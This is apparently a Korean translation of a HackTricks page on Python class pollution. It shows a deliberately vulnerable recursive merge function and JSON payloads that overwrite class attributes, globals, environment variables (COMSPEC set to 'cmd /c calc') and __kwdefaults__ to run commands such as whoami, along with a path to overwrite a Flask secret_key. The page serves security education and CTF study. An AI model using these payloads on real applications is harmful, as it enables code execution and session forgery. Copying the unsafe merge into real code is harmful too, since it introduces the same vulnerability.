# <span class="translation-source-anchor" id="class-pollution-pythons-prototype-pollution"></span>클래스 오염(Python의 프로토타입 오염)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-example"></span>기본 예시

인스턴스의 클래스 참조를 통해 `__qualname__`을 변경하면 해당 클래스와 변경 가능한 기반 클래스가 업데이트됩니다.<sup>[[1]](#references)</sup>

```python
class Company: pass
class Developer(Company): pass
class Entity(Developer): pass

c = Company()
d = Developer()
e = Entity()

print(c) #<__main__.Company object at 0x1043a72b0>
print(d) #<__main__.Developer object at 0x1041d2b80>
print(e) #<__main__.Entity object at 0x1041d2730>

e.__class__.__qualname__ = 'Polluted_Entity'

print(e) #<__main__.Polluted_Entity object at 0x1041d2730>

e.__class__.__base__.__qualname__ = 'Polluted_Developer'
e.__class__.__base__.__base__.__qualname__ = 'Polluted_Company'

print(d) #<__main__.Polluted_Developer object at 0x1041d2b80>
print(c) #<__main__.Polluted_Company object at 0x1043a72b0>
```

## <span class="translation-source-anchor" id="basic-vulnerability-example"></span>기본 취약점 예시

재귀적 병합은 공격자가 제어하는 매핑 키를 받아 항목 또는 속성 접근을 통해 중첩된 값을 쓸 수 있습니다.<sup>[[1]](#references)</sup>

```python
# Initial state
class Employee: pass
emp = Employee()
print(vars(emp)) #{}

# Vulenrable function
def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)


USER_INPUT = {
    "name":"Ahemd",
    "age": 23,
    "manager":{
        "name":"Sarah"
    }
}

merge(USER_INPUT, emp)
print(vars(emp)) #{'name': 'Ahemd', 'age': 23, 'manager': {'name': 'Sarah'}}
```

## <span class="translation-source-anchor" id="gadget-examples"></span>가젯 예시

<details>

<summary>클래스 속성 기본값을 RCE로 이어지게 만들기(subprocess)</summary>

공유 기반 클래스는 형제 클래스의 명령 실행 가젯이 사용하는 기본 속성을 제공할 수 있습니다.<sup>[[1]](#references)</sup>

```python
from os import popen
class Employee: pass # Creating an empty class
class HR(Employee): pass # Class inherits from Employee class
class Recruiter(HR): pass # Class inherits from HR class

class SystemAdmin(Employee): # Class inherits from Employee class
    def execute_command(self):
        command = self.custom_command if hasattr(self, 'custom_command') else 'echo Hello there'
        return f'[!] Executing: "{command}", output: "{popen(command).read().strip()}"'

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

USER_INPUT = {
    "__class__":{
        "__base__":{
            "__base__":{
                "custom_command": "whoami"
            }
        }
    }
}

recruiter_emp = Recruiter()
system_admin_emp = SystemAdmin()

print(system_admin_emp.execute_command())
#> [!] Executing: "echo Hello there", output: "Hello there"

# Create default value for Employee.custom_command
merge(USER_INPUT, recruiter_emp)

print(system_admin_emp.execute_command())
#> [!] Executing: "whoami", output: "abdulrah33m"
```

</details>

<details>

<summary><code>globals</code>를 통해 다른 클래스와 전역 변수 오염시키기</summary>

함수의 `__globals__` 매핑은 해당 모듈에서 정의된 메서드로 접근할 수 있는 모듈 네임스페이스를 노출합니다.<sup>[[1]](#references)[[4]](#references)</sup>

```python
def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class User:
    def __init__(self):
        pass

class NotAccessibleClass: pass

not_accessible_variable = 'Hello'

merge({'__class__':{'__init__':{'__globals__':{'not_accessible_variable':'Polluted variable','NotAccessibleClass':{'__qualname__':'PollutedClass'}}}}}, User())

print(not_accessible_variable) #> Polluted variable
print(NotAccessibleClass) #> <class '__main__.PollutedClass'>
```

</details>

<details>

<summary>임의의 subprocess 실행</summary>

Windows에서 `Popen(..., shell=True)`은 기본 셸로 `COMSPEC` 환경 변수를 사용하므로, 이 가젯은 환경 변수에 기반한 명령 리디렉션을 보여 줍니다.<sup>[[1]](#references)[[5]](#references)</sup>

```python
import subprocess, json

class Employee:
    def __init__(self):
        pass

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

# Overwrite env var "COMSPEC" to execute a calc
USER_INPUT = json.loads('{"__init__":{"__globals__":{"subprocess":{"os":{"environ":{"COMSPEC":"cmd /c calc"}}}}}}') # attacker-controlled value

merge(USER_INPUT, Employee())

subprocess.Popen('whoami', shell=True) # Calc.exe will pop up
```

</details>

<details>

<summary>덮어쓰기<strong><code>__kwdefaults__</code></strong></summary>

Python 문서에서는 `__kwdefaults__`를 키워드 전용 매개변수의 기본값 매핑으로 설명합니다. 키워드 전용 매개변수는 함수 정의에서 `*` 또는 `*args` 뒤에 옵니다.<sup>[[4]](#references)</sup> 다음 가젯은 오염된 함수 경로를 통해 해당 매핑을 덮어씁니다.<sup>[[1]](#references)</sup>

```python
from os import system
import json

def merge(src, dst):
    # Recursive merge function
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

class Employee:
    def __init__(self):
        pass

def execute(*, command='whoami'):
    print(f'Executing {command}')
    system(command)

print(execute.__kwdefaults__) #> {'command': 'whoami'}
execute() #> Executing whoami
#> user

emp_info = json.loads('{"__class__":{"__init__":{"__globals__":{"execute":{"__kwdefaults__":{"command":"echo Polluted"}}}}}}') # attacker-controlled value
merge(emp_info, Employee())

print(execute.__kwdefaults__) #> {'command': 'echo Polluted'}
execute() #> Executing echo Polluted
#> Polluted
```

</details>

<details>

<summary>여러 파일에 걸친 Flask 비밀 키 덮어쓰기</summary>

오염된 객체의 클래스가 애플리케이션의 진입점 모듈과 다른 모듈에 있으면, 해당 메서드의 `__globals__`는 처음에 클래스 모듈의 네임스페이스를 노출합니다. 그런 다음 로더와 `sys.modules.__main__`을 따라가면 진입점 모듈과 그 안의 Flask `app` 객체에 접근할 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

Flask는 세션 쿠키에 서명할 때 `app.secret_key`를 사용하므로, 이 키를 알면 공격자가 유효한 세션 데이터를 만들 수 있습니다.<sup>[[6]](#references)</sup>

원본 글에서는 `app.secret_key`에 도달하는 다음 경로를 보여 줍니다. CTFtime에서도 해당 글의 사본을 볼 수 있습니다.<sup>[[2]](#references)[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

키를 변경하면 대체 세션 쿠키에 서명할 수 있으며 권한 상승으로 이어질 수도 있습니다. [Flask 세션 도구 페이지](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign)를 참조하세요.<sup>[[6]](#references)</sup>

</details>

읽기 전용 가젯을 더 살펴보려면 다음 페이지도 확인하세요:


{{#ref}}
python-internal-read-gadgets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Python의 프로토타입 오염](https://blog.abdulrah33m.com/prototype-pollution-in-python/)
- [2] [idekCTF 2022 task manager 풀이 글(원문)](https://kdxcxs.github.io/posts/wp/idekctf-2022-task-manager-wp/)
- [3] [CTFtime - idekCTF 2022: task manager 풀이 글](https://ctftime.org/writeup/36082)
- [4] [inspect — 실시간 객체 검사](https://docs.python.org/3/library/inspect.html)
- [5] [subprocess — 하위 프로세스 관리](https://docs.python.org/3/library/subprocess.html)
- [6] [빠른 시작 — Flask 문서](https://flask.palletsprojects.com/en/stable/quickstart/)

{{#include ../../banners/hacktricks-training.md}}
